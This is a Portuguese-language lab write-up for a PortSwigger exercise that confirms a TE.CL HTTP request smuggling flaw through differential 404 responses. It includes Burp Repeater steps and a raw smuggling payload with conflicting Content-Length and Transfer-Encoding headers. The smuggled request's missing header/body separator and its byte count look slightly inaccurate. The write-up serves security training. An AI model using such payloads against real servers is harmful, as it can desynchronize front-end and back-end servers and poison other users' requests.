# Lab 05 — HTTP request smuggling, confirming a TE.CL vulnerability via differential responses

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/request-smuggling/lab-confirming-te-cl-via-differential-responses  
**Categoria:** HTTP Request Smuggling

## Objetivo
Confirmar a vulnerabilidade TE.CL obtendo uma resposta 404 em uma requisição normal, usando respostas diferenciais.

## Vulnerabilidade
**TE.CL com detecção via differential response**: O front-end usa Transfer-Encoding (processa chunks), o back-end usa Content-Length. A requisição de ataque deixa um prefixo `POST /404` no socket do back-end. A próxima requisição normal recebe 404, confirmando o smuggling.

## Configuração do Burp Suite
- Desmarque "Update Content-Length" no Repeater (para preservar o CL manual de `4`)
- Protocolo: HTTP/1
- Requisições em **conexões separadas**

## Passos para resolver
1. No Repeater, desmarque "Update Content-Length"
2. Abra dois tabs separados
3. **Tab 1:** cole a Requisição 1 (ataque)
4. **Tab 2:** cole a Requisição 2 (normal)
5. Envie Tab 1, depois imediatamente Tab 2 em conexão nova
6. Resposta 404 no Tab 2 → TE.CL confirmado, lab resolvido

## Payload HTTP Raw

### Requisição 1 — Ataque (nova conexão)
```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

5e
POST /404 HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
x=1
0

```

### Requisição 2 — Normal (nova conexão)
```http
GET / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
```

## Por que funciona
1. **Front-end (usa TE):** processa chunk `5e` (94 bytes) e chunk `0`, encaminha tudo
2. **Back-end (usa CL=4):** lê apenas `5e\r\n` (4 bytes), considera requisição completa
3. O restante — `POST /404 HTTP/1.1\r\nContent-Type: ...\r\nContent-Length: 15\r\nx=1\r\n0\r\n\r\n` — fica no socket do back-end
4. **Requisição 2:** o back-end prepend o `POST /404` acumulado à nova conexão
5. Back-end processa `POST /404` → retorna 404 ao cliente da requisição 2

**Nota:** `5e` hex = 94 bytes. Conte exatamente os bytes do bloco smugglado: `POST /404 HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\nx=1\r\n`. Se o lab usar tamanho diferente, recalcule o valor hexadecimal.
